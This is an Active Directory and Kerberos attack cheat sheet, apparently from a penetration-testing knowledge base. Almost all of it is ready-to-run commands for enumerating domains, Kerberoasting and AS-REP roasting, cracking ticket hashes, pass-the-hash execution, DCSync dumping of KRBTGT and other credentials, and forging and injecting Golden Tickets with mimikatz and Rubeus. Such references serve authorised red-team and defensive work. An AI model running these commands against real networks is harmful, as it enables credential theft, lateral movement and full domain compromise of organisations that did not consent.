---
title: Active Directory
description: >-
  Active Directory and Kerberos commands for mapping domains, assessing ticket
  abuse, and validating common lateral-movement paths.
icon: spray-can
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Active Directory

## Active Directory & Kerberos — Cheat Sheet

{% hint style="info" %}
**What is Active Directory?**

Active Directory is Microsoft's identity and policy platform for Windows domains. Its Kerberos tickets, directory permissions, and trust relationships create paths that can be mapped and assessed from a domain foothold.
{% endhint %}

<details open>

<summary>Domain Enumeration</summary>

{% code title="List domain user accounts" overflow="wrap" %}
```powershell
net user /domain
```
{% endcode %}

{% code title="Inspect Domain Admins membership" overflow="wrap" %}
```powershell
net group "Domain Admins" /domain
```
{% endcode %}

{% code title="Identify domain controllers" overflow="wrap" %}
```powershell
nltest /dclist:<domain>
```
{% endcode %}

{% code title="Enumerate users with Active Directory PowerShell" overflow="wrap" %}
```powershell
Get-ADUser -Filter * -Properties * | Select Name,SamAccountName,Enabled
```
{% endcode %}

{% code title="Retrieve Domain Admins with PowerShell" overflow="wrap" %}
```powershell
Get-ADGroupMember "Domain Admins" | Select Name,SamAccountName
```
{% endcode %}

{% code title="Query user objects over LDAP" overflow="wrap" %}
```bash
ldapsearch -H ldap://<DC_IP> -x -b "dc=domain,dc=com" "(objectClass=user)" sAMAccountName
```
{% endcode %}

{% code title="Collect BloodHound relationship data" overflow="wrap" %}
```bash
bloodhound-python -u user -p pass -d domain.com -c All --zip
```
{% endcode %}

</details>

<details open>

<summary>Kerberoasting</summary>

{% code title="Request service-ticket hashes with Impacket" overflow="wrap" %}
```bash
python3 GetUserSPNs.py domain.com/user:password -dc-ip <DC_IP> -request
```
{% endcode %}

{% code title="Export Kerberos service-ticket hashes" overflow="wrap" %}
```powershell
Rubeus.exe kerberoast /outfile:hashes.txt
```
{% endcode %}

{% code title="Crack Kerberos TGS hashes" overflow="wrap" %}
```bash
hashcat -m 13100 -a 0 hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>AS-REP Roasting</summary>

{% code title="Request AS-REP material without credentials" overflow="wrap" %}
```bash
python3 GetNPUsers.py domain.com/ -dc-ip <DC_IP> -usersfile users.txt -no-pass
```
{% endcode %}

{% code title="Export accounts without pre-authentication" overflow="wrap" %}
```powershell
Rubeus.exe asreproast /outfile:asrep_hashes.txt
```
{% endcode %}

{% code title="Crack AS-REP hashes" overflow="wrap" %}
```bash
hashcat -m 18200 -a 0 asrep_hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>Pass-the-Hash</summary>

{% code title="Authenticate over SMB with Impacket PsExec" overflow="wrap" %}
```bash
python3 psexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

{% code title="Validate an NTLM hash over SMB" overflow="wrap" %}
```bash
crackmapexec smb target -u user -H NTLM_HASH
```
{% endcode %}

{% code title="Execute through WMI using an NTLM hash" overflow="wrap" %}
```bash
python3 wmiexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

</details>

<details open>

<summary>Directory Replication</summary>

{% code title="Retrieve domain credential material with Impacket" overflow="wrap" %}
```bash
python3 secretsdump.py domain/user:pass@<DC_IP>
```
{% endcode %}

{% code title="Request the KRBTGT account through DCSync" overflow="wrap" %}
```powershell
mimikatz # lsadump::dcsync /domain:domain.com /user:krbtgt
```
{% endcode %}

</details>

<details open>

<summary>Kerberos Ticket Operations</summary>

{% code title="Create and inject a Golden Ticket" overflow="wrap" %}
```powershell
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:<SID> /krbtgt:<NTLM> /ptt
```
{% endcode %}

{% code title="Load an existing Kerberos ticket" overflow="wrap" %}
```powershell
mimikatz # kerberos::ptt ticket.kirbi
```
{% endcode %}

{% code title="Inject a base64-encoded ticket with Rubeus" overflow="wrap" %}
```powershell
Rubeus.exe ptt /ticket:<base64_ticket>
```
{% endcode %}

{% code title="Request a service ticket while impersonating a user" overflow="wrap" %}
```bash
python3 getST.py -spn cifs/<target> -impersonate Administrator domain.com/user:pass
```
{% endcode %}

</details>
